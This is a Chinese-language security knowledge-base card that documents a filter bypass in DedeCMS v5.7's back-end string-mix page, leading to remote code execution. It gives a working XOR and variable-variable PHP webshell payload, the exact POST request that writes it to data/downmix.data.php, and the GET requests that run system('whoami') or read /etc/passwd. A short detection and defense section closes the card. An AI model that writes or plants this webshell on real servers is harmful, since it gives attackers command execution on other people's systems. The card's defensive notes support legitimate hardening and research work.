---
id: web-php-rce-dedecms-stringmix-xor-get-variable-function-bypass
title: DedeCMS 后台字符串混淆页禁用函数/超全局变量过滤绕过：异或构造 _GET 变量名，用可变变量下标从 URL 取函数名与参数调用任意函数写 WebShell
type: scenario
domain: web
path: web/php/rce
technique: dedecms-stringmix-disable-funs-xor-get-variable-variable-dynamic-call-bypass
tags:
- php
- dedecms
- cms
- waf-bypass
- blacklist-bypass
- xor
- variable-variable
- dynamic-call
- webshell
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1049
  verified_at: '2026-12-10T18:48:24+08:00'
  notes: 已对照原文全文与16张图核对：article_string_mix.php经csrf_check后写data/downmix.data.php、两层正则过滤、异或构造_GET与可变变量动态调用、短标签无边距使内层检查失效、~仅影响回显乱码均与原文图一致；affected_versions原文未标注未设置
url: /docs/web/php/rce/web-php-rce-dedecms-stringmix-xor-get-variable-function-bypass/
draft: false
kb_aliases:
- 防采集混淆字符串管理绕过
- article_string_mix.php 写马绕过
- 织梦 WAF 绕过 getshell
- $<>/^花括号异或 _GET
- 可变变量函数调用
- downmix.data.php webshell
- PHP 禁用函数黑名单绕过
---

## 一句话结论

DedeCMS v5.7 后台“防采集混淆字符串管理”（article_string_mix.php）会把提交内容写入 web 可访问的 `data/downmix.data.php`，写入前有一层恶意代码文本过滤：敏感函数名、`$_GET` 等超全局变量、`$var(...)` 动态调用、`@$var(` 与反引号都按正则拦截，直接写 `call_user_func_array('system',...)`、`array_map('system',...)` 均被拒不落盘。但过滤只是字符串黑名单，不阻止 PHP 的变量函数语义：先用 `$_='$<>/'^'{{{{'` 按位异或出 `_GET`（源码不出现该字面量），再以可变变量 `${$_}[_]`、`${$_}[__]` 从 URL 参数取函数名与参数并用 `@` 抑制错误调用，最终 `?_=system&__=whoami` 即可执行命令，整个 payload 不包含任何被禁的函数名或超全局变量字面量。

## 原理

- **写入点**：`dopost=save` 分支经 `csrf_check()` 后，把 `stripslashes($allsource)` 直接 `fopen(DEDEDATA.'/downmix.data.php','w')` + `fwrite` 写盘；DEDEDATA 位于站点 web 根内，`.php` 文件被 Web 服务器解析执行，浏览器访问该路径即触发（写 `<?php echo 1;?>` 后页面回显 `1` 可验证）。
- **过滤一（函数/变量黑名单）**：`$cfg_disable_funs` 含 `phpinfo,eval,assert,exec,passthru,shell_exec,system,proc_open,popen,curl_exec,curl_multi_exec,parse_ini_file,show_source,file_put_contents,fsockopen,fopen,fwrite,preg_replace` 以及 `[$]GLOBALS,[$]_GET,[$]_POST,[$]_REQUEST,[$]_FILES,[$]_COOKIE,[$]_SERVER,include,require,create_function,array_map,call_user_func,call_user_func_array` 等；逐项用 `#[^a-z]+['"]*{name}['"]*[\s]*[([{']#i` 匹配。该正则允许名字两侧带引号，所以 `'system'` 这样的字符串也会命中；又要求名字前是非字母字符，正常调用与字符串形态都被覆盖。
- **过滤二（PHP 上下文内的动态调用）**：若内容匹配 `#^[\s\S]+<\?(php|=)?[\s]+#i`（存在 `<?php ` 或 `<?= ` 且标签后有空白），再做三层检查：`#[@]?[$][_0-9a-z]+[\s]*[(][\s\S]*[)][\s]*[;]#iU` 拦 `$var(...);` 形式的变量函数调用；`#[@][$][_0-9a-z]+[\s]*[(]` 拦 `@$var(`；反引号执行也在此拦截。这是“动态变量调用”被重点封堵的原因。
- **绕过链条**：
  1. **函数名不进源码**：被调用函数名由 `$_GET['_']` 在运行时提供（`?_=system`），源码里没有 `system` 等禁用字。
  2. **`_GET` 不进源码**：`$_='$<>/'^'{{{{'` 对四个字符逐字节异或：`$`(0x24)^`{`(0x7B)=`_`、`<`(0x3C)^`{`=`G`、`>`(0x3E)^`{`=`E`、`/`(0x2F)^`{`=`T`，拼出 `_GET` 赋给合法变量名 `$_`（下划线）。
  3. **可变变量取超全局**：`${$_}` 以 `$_` 的值为变量名，等价于 `$_GET`；`${$_}[_]`/`${$_}[__]` 即 `$_GET['_']`/`$_GET['__']`，源码中始终不出现 `$_GET` 字面量。
  4. **动态调用正则失配**：`${$_}[_] (...)` 中 `$` 后紧跟 `{`，且 `_` 与 `(` 之间隔着 `}]`，不满足 `$[_0-9a-z]+[\s]*[(]`；`@` 前缀后同样不是 `$名(` 形态，从而避开“动态变量调用”两条正则。
  5. **短标签旁路**：payload 以 `<?=` 开头且后接 `~`（无空白），外层 `#^[\s\S]+<\?(php|=)?[\s]+#i` 不成立，内层两条动态调用与反引号检查整体被跳过；即便检查生效，第 4 步的形态也不匹配。
  6. **`~` 的作用**：本机 PHP 7.3.4 实测 `~$a=expr` 是合法语句——赋值照常发生，`~` 只把赋值表达式的值按位取反交给 `<?=` 回显，页面因此出现少量乱码前缀，但不影响后续语句执行。
- **最终效果**：写入的 `<?=~$_='$<>/'^'{{{{';@${$_}[_](@${$_}[__]);` 访问时执行 `$_GET['_']($_GET['__'])`，即 `system('whoami')`，页面输出乱码前缀加命令结果；换 `_`/`__` 参数即可执行任意函数。

## 触发条件

- 已取得 DedeCMS 后台会话且具备 `sys_StringMix` 权限（系统 → 防采集混淆字符串管理），请求需带与当前会话一致的 CSRF token。
- `DEDEDATA`（`data/` 目录）在 web 根内可写、`.php` 数据文件可被直接访问执行。
- 目标 PHP 支持短标签 `<?=`（5.5+ 默认开启）与可变变量语义；过滤为文本正则黑名单（本例为加固过的 v5.7，禁用函数与超全局变量字面量均被拦）。
- 原文环境为 PHP 7.x：`${$_}[_]` 里未加引号的下标 `_`/`__` 依赖“未定义常量按字符串处理并告警”的旧行为（告警被 `@` 抑制）；PHP 8 下未定义常量会抛 Error，需改写成 `${$_}['_']`/`${$_}['__']`（仍不出现 `$_GET` 字面量与 `$名(` 形态，绕过性不变）。
- 目标未禁用可变变量/短标签、未做 AST 级语义审查；若 `_`、`__` 参数名被 WAF 额外限制，可换其它下标名并同步 payload。

## 利用步骤

1. 登录后台进入“防采集混淆字符串管理”，从源码或抓包确认目标文件固定为 `DEDEDATA.'/downmix.data.php'`；先写 `<?php echo 1;?>` 并访问 `/data/downmix.data.php`，确认回显 `1`（写入并执行成功）。
2. 记录会话 CSRF token，提交 `dopost=save&token=<token>&allsource=<payload>`，payload 为 `<?=~$_='$<>/'^'{{{{';@${$_}[_](@${$_}[__]);`。
3. 以 `?_=system&__=whoami` 访问 `/data/downmix.data.php`，看到命令输出；替换 `_`/`__` 执行任意函数与参数（如 `_=file_get_contents&__=/etc/passwd`，需确认该函数不在黑名单）。

## PoC

写马请求（关键字段）：

```http
POST /dede/article_string_mix.php HTTP/1.1
Host: dedecms:5135
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<管理员会话>; ...

dopost=save&token=<会话token>&allsource=<?=~$_='$<>/'^'{{{{';@${$_}[_](@${$_}[__]);
```

命令执行：

```text
GET /data/downmix.data.php?_=system&__=whoami
```

异或生成关系：`$`^`{`=`_`、`<`^`{`=`G`、`>`^`{`=`E`、`/`^`{`=`T` → `_GET`。

## 变体与关联

- 同页写入点在无过滤的 DedeCMS V6.0.3 上可直接 `allsource=<?php ...?>` 写马（另见 [[web-php-rce-dedecms-v6-template-rand-string-mix-param-file-write]]）；本卡是其加固回显版本上的黑名单绕过。
- 同类 PHP 黑名单绕过思路：拼接/大小写/命名空间（`\system`）、`chr()`/base64 解码构造函数名、`${'_GET'}` 直接可变变量等；核心是让源码不出现被禁字面量与 `$名(` 形态。
- 若过滤升级为 AST/语义分析、禁用短标签 `<?=`、禁止可变变量 `${` 与 `^`/`~` 运算，本 payload 失效，需要换构造方式（如数组回调、对象魔术方法）并重新验证。
- 原文提醒该手法属“老式免杀”，对现代杀软/EDR 的静态查杀未必有效，但对这类仅做文本黑名单的 CMS 内置过滤仍然成立。

## 检测与防御

- 移除或限制后台 `article_string_mix.php`/`article_template_rand.php` 等一次性维护脚本；`data/` 目录禁止解析 PHP 并移出可访问范围。
- 写入内容改用 AST/语法级审查：拒绝变量函数调用、可变变量 `${`、`@` 错误抑制、短标签与反引号，而非仅黑名单匹配字符串；同时校验调用名白名单。
- 日志侧监控 `allsource` 中出现 `^`、`${$`、`@$`、`<?=` 的请求与 `data/*.php` 被写入非数据内容的变更；对反复以同一参数名（如 `_`/`__`）传函数名与参数的访问做 webshell 行为告警。
- 会话与权限最小化：`sys_StringMix` 仅授予必要人员，CSRF token 不能替代内容安全审查。
